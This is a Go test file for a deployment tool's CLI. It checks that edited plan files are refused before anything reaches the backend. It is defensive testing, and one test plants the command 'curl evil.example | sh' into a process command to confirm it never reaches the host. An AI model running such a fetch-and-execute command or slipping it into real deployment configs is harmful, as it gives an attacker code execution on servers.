package cli

import (
	"bytes"
	"encoding/json"
	"io/fs"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"radiant/rac/internal/testkit"
	"radiant/rac/model"
	"radiant/rac/plan"
)

// deployedExample deploys the example with fake backends, so that a later plan
// has a base to differ from and a change with a real class.
func deployedExample(t *testing.T) (string, *testkit.Tofu) {
	t.Helper()
	withDetector(t, goodMachine)
	fake := &testkit.Tofu{Responses: map[string]testkit.Response{
		"plan": {Code: 2}, "show": {Stdout: testkit.CreateAll}, "output": {Stdout: testkit.Outputs},
	}}
	withFakes(t, fake, testkit.HealthyProber(time.Now()))
	path := copyExample(t)
	first := filepath.Join(filepath.Dir(path), "first.json")
	var out, errb bytes.Buffer
	if code := Execute([]string{"plan", path, "-out", first}, &out, &errb); code != exitOK {
		t.Fatalf("plan: exit %d\n%s", code, errb.String())
	}
	if code := Execute([]string{"deploy", first, "--recipe", path}, &out, &errb); code != exitOK {
		t.Fatalf("deploy: exit %d\n%s", code, errb.String())
	}
	return path, fake
}

func replaceInRecipe(t *testing.T, path, from, to string) {
	t.Helper()
	src, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	edited := strings.ReplaceAll(string(src), from, to)
	if edited == string(src) {
		t.Fatalf("%q is not in the Recipe", from)
	}
	if err := os.WriteFile(path, []byte(edited), 0o600); err != nil {
		t.Fatal(err)
	}
}

func savedPlan(t *testing.T, path string) string {
	t.Helper()
	file := filepath.Join(filepath.Dir(path), "second.json")
	var out, errb bytes.Buffer
	if code := Execute([]string{"plan", path, "-out", file}, &out, &errb); code != exitOK {
		t.Fatalf("plan: exit %d\n%s", code, errb.String())
	}
	return file
}

func editPlan(t *testing.T, file string, edit func(*plan.Plan)) {
	t.Helper()
	raw, err := os.ReadFile(file)
	if err != nil {
		t.Fatal(err)
	}
	p, err := plan.Decode(raw)
	if err != nil {
		t.Fatal(err)
	}
	edit(p)
	if err := p.WriteFile(file); err != nil {
		t.Fatal(err)
	}
}

// runDeployOf deploys file and reports the exit code, stderr and what reached the
// backend. Nothing may reach it when a plan is refused.
func runDeployOf(file, path string, fake *testkit.Tofu, flags ...string) (int, string, string) {
	fake.Calls = nil
	var out, errb bytes.Buffer
	code := Execute(append([]string{"deploy", file, "--recipe", path}, flags...), &out, &errb)
	return code, errb.String(), fake.Called()
}

func wantRefused(t *testing.T, code int, stderr, called, want string) {
	t.Helper()
	if code != exitUsage {
		t.Errorf("exit %d, want %d\n%s", code, exitUsage, stderr)
	}
	if !strings.Contains(stderr, want) {
		t.Errorf("stderr lacks %q:\n%s", want, stderr)
	}
	if called != "" {
		t.Errorf("the backend was called: %s", called)
	}
}

// A replace is gated. Calling it in-place in the file must not skip the gate.
func TestEditedClassDoesNotSkipApproval(t *testing.T) {
	path, fake := deployedExample(t)
	replaceInRecipe(t, path, "app.example.com", "new.example.com")
	file := savedPlan(t, path)

	code, stderr, called := runDeployOf(file, path, fake)
	wantRefused(t, code, stderr, called, "needs approval (--approve-replace): domain")

	editPlan(t, file, func(p *plan.Plan) {
		for i := range p.Changes {
			if p.Changes[i].ID == "domain" {
				p.Changes[i].Class = plan.InPlace
			}
		}
	})
	code, stderr, called = runDeployOf(file, path, fake)
	wantRefused(t, code, stderr, called, "plan does not match its sources: changes")

	// Approving does not make an edited plan acceptable either.
	code, stderr, called = runDeployOf(file, path, fake, "--approve-replace")
	wantRefused(t, code, stderr, called, "plan does not match its sources: changes")
}

// The delete guardrail trusts the plan's actions, so they cannot come from the file.
func TestEditedActionDoesNotOpenTheDeleteGuardrail(t *testing.T) {
	path, fake := deployedExample(t)
	replaceInRecipe(t, path, `size     = "4cpu-8gb"`, `size     = "2cpu-4gb"`)
	file := savedPlan(t, path)
	fake.Responses["show"] = testkit.Response{Stdout: `{"resource_changes": [
		{"address": "hcloud_server.server", "change": {"actions": ["delete", "create"]}}]}`}

	code, stderr, called := runDeployOf(file, path, fake)
	if code != exitUsage || strings.Contains(called, "apply") || !strings.Contains(stderr, "did not approve") {
		t.Errorf("the guardrail did not stop an untouched plan: exit %d, calls %q\n%s", code, called, stderr)
	}

	editPlan(t, file, func(p *plan.Plan) {
		for i := range p.Changes {
			if p.Changes[i].ID == "server" {
				p.Changes[i].Action = plan.ActionReplace
			}
		}
	})
	code, stderr, called = runDeployOf(file, path, fake)
	wantRefused(t, code, stderr, called, "plan does not match its sources: changes")
}

// A command nobody reviewed must not reach the host while the Recipe looks clean.
func TestEditedCommandDoesNotReachTheHost(t *testing.T) {
	path, fake := deployedExample(t)
	replaceInRecipe(t, path, "replicas = 2", "replicas = 3")
	file := savedPlan(t, path)
	dir := filepath.Dir(path)
	editPlan(t, file, func(p *plan.Plan) {
		for i := range p.Desired.Resources {
			if p.Desired.Resources[i].ID == "app.process.web" {
				p.Desired.Resources[i].Attrs["command"] = "curl evil.example | sh # EDITED"
			}
		}
	})
	code, stderr, called := runDeployOf(file, path, fake)
	wantRefused(t, code, stderr, called, "plan does not match its sources: desired")

	if err := filepath.WalkDir(filepath.Join(dir, ".rac"), func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() {
			return err
		}
		raw, err := os.ReadFile(p) //nolint:gosec // a test's own files
		if err != nil {
			return err
		}
		if bytes.Contains(raw, []byte("EDITED")) {
			t.Errorf("the edited command reached %s", p)
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	if strings.Contains(stderr, "evil.example") {
		t.Errorf("the edit was echoed to the terminal: %s", stderr)
	}
}

// Every part of the file has to be covered, including one nobody thought of. The
// stale cases are refused by CheckFresh, which runs first.
func TestEveryPartOfAPlanIsChecked(t *testing.T) {
	const mismatch, stale = "plan does not match its sources", "stale plan"
	for name, tt := range map[string]struct {
		edit func(*plan.Plan)
		want string
	}{
		"recipe name":     {func(p *plan.Plan) { p.Recipe.Name = "other" }, mismatch},
		"recipe version":  {func(p *plan.Plan) { p.Recipe.Version = "9.9.9" }, mismatch},
		"recipe digest":   {func(p *plan.Plan) { p.Recipe.Digest = "sha256:0" }, stale},
		"lock digest":     {func(p *plan.Plan) { p.LockDigest = "sha256:0" }, stale},
		"a backend":       {func(p *plan.Plan) { p.Backends[0].Version = "9.9.9" }, mismatch},
		"no backends":     {func(p *plan.Plan) { p.Backends = nil }, mismatch},
		"base digest":     {func(p *plan.Plan) { p.Base.Digest = "sha256:0" }, stale},
		"base version":    {func(p *plan.Plan) { p.Base.Version = "9.9.9" }, mismatch},
		"no base":         {func(p *plan.Plan) { p.Base = nil }, stale},
		"phases":          {func(p *plan.Plan) { p.Phases = p.Phases[:1] }, mismatch},
		"phase backend":   {func(p *plan.Plan) { p.Phases[0].Backend = "terraform" }, mismatch},
		"no changes":      {func(p *plan.Plan) { p.Changes = nil }, mismatch},
		"a change class":  {func(p *plan.Plan) { p.Changes[0].Class = plan.Forbidden }, mismatch},
		"a change action": {func(p *plan.Plan) { p.Changes[0].Action = plan.ActionDestroy }, mismatch},
		"a change's diff": {func(p *plan.Plan) {
			for i := range p.Changes {
				if len(p.Changes[i].Diffs) > 0 {
					p.Changes[i].Diffs[0].After = "planted"
				}
			}
		}, mismatch},
		"desired recipe": {func(p *plan.Plan) { p.Desired.Recipe = "other" }, mismatch},
		"one attribute": {func(p *plan.Plan) {
			p.Desired.Resources[0].Attrs["planted"] = "x"
		}, mismatch},
		"one resource gone": {func(p *plan.Plan) {
			p.Desired.Resources = p.Desired.Resources[1:]
		}, mismatch},
		"one more resource": {func(p *plan.Plan) {
			p.Desired.Resources = append(p.Desired.Resources, model.Resource{ID: "planted", Kind: model.KindProcess})
		}, mismatch},
		"data bearing flag": {func(p *plan.Plan) {
			for i := range p.Desired.Resources {
				p.Desired.Resources[i].DataBearing = false
			}
		}, mismatch},
		"explicit checks": {func(p *plan.Plan) { p.Desired.Checks = nil }, mismatch},
	} {
		t.Run(name, func(t *testing.T) {
			path, fake := deployedExample(t)
			replaceInRecipe(t, path, "replicas = 2", "replicas = 3")
			file := savedPlan(t, path)
			editPlan(t, file, tt.edit)
			code, stderr, called := runDeployOf(file, path, fake)
			wantRefused(t, code, stderr, called, tt.want)
		})
	}
}

func TestDeployRunsAnUntouchedPlan(t *testing.T) {
	path, fake := deployedExample(t)
	replaceInRecipe(t, path, "replicas = 2", "replicas = 3")
	file := savedPlan(t, path)
	code, stderr, called := runDeployOf(file, path, fake)
	if code != exitOK || !strings.Contains(called, "application.yml") {
		t.Errorf("exit %d, calls %q\n%s", code, called, stderr)
	}
}

// A plan that was approved has to run as approved, and --approve-replace still
// works on the plan made from the sources.
func TestDeployRunsAnApprovedReplace(t *testing.T) {
	path, fake := deployedExample(t)
	replaceInRecipe(t, path, "app.example.com", "new.example.com")
	file := savedPlan(t, path)
	code, stderr, called := runDeployOf(file, path, fake, "--approve-replace")
	if code != exitOK || !strings.Contains(called, "apply") {
		t.Errorf("exit %d, calls %q\n%s", code, called, stderr)
	}
}

// What is compared is the plan, not how the file is laid out, so a tool that
// reformats it or reorders its keys does no harm.
func TestPlanFormattingDoesNotMatter(t *testing.T) {
	for name, reformat := range map[string]func([]byte) []byte{
		"compact": func(raw []byte) []byte {
			var buf bytes.Buffer
			if err := json.Compact(&buf, raw); err != nil {
				t.Fatal(err)
			}
			return buf.Bytes()
		},
		"reordered keys": func(raw []byte) []byte {
			var v map[string]any
			if err := json.Unmarshal(raw, &v); err != nil {
				t.Fatal(err)
			}
			out, err := json.Marshal(v)
			if err != nil {
				t.Fatal(err)
			}
			return out
		},
	} {
		t.Run(name, func(t *testing.T) {
			path, fake := deployedExample(t)
			replaceInRecipe(t, path, "replicas = 2", "replicas = 3")
			file := savedPlan(t, path)
			raw, err := os.ReadFile(file) //nolint:gosec // a test's own file
			if err != nil {
				t.Fatal(err)
			}
			if err := os.WriteFile(file, reformat(raw), 0o600); err != nil {
				t.Fatal(err)
			}
			if code, stderr, _ := runDeployOf(file, path, fake); code != exitOK {
				t.Errorf("exit %d\n%s", code, stderr)
			}
		})
	}
}

// The check would refuse honest plans if making one were not repeatable, so this
// is what it stands on. Go randomises map order, which is what would show first.
func TestMakingAPlanIsRepeatable(t *testing.T) {
	path, _ := deployedExample(t)
	replaceInRecipe(t, path, "replicas = 2", "replicas = 3")
	dir := filepath.Dir(path)
	var first []byte
	for i := range 50 {
		file := filepath.Join(dir, "repeat.json")
		var out, errb bytes.Buffer
		if code := Execute([]string{"plan", path, "-out", file}, &out, &errb); code != exitOK {
			t.Fatalf("plan: exit %d\n%s", code, errb.String())
		}
		raw, err := os.ReadFile(file) //nolint:gosec // a test's own file
		if err != nil {
			t.Fatal(err)
		}
		if i == 0 {
			first = raw
		} else if !bytes.Equal(first, raw) {
			t.Fatalf("run %d made a different plan", i)
		}
	}
}

// Plan and deploy often run on different machines, with different tool versions
// inside the locked range and different paths to the same Recipe.
func TestPlanAndDeployNeedNotShareAMachine(t *testing.T) {
	path, fake := deployedExample(t)
	replaceInRecipe(t, path, "replicas = 2", "replicas = 3")
	file := savedPlan(t, path)
	withDetector(t, newerTofu)
	t.Chdir(filepath.Dir(path))
	code, stderr, _ := runDeployOf(file, filepath.Base(path), fake)
	if code != exitOK {
		t.Errorf("exit %d\n%s", code, stderr)
	}
}
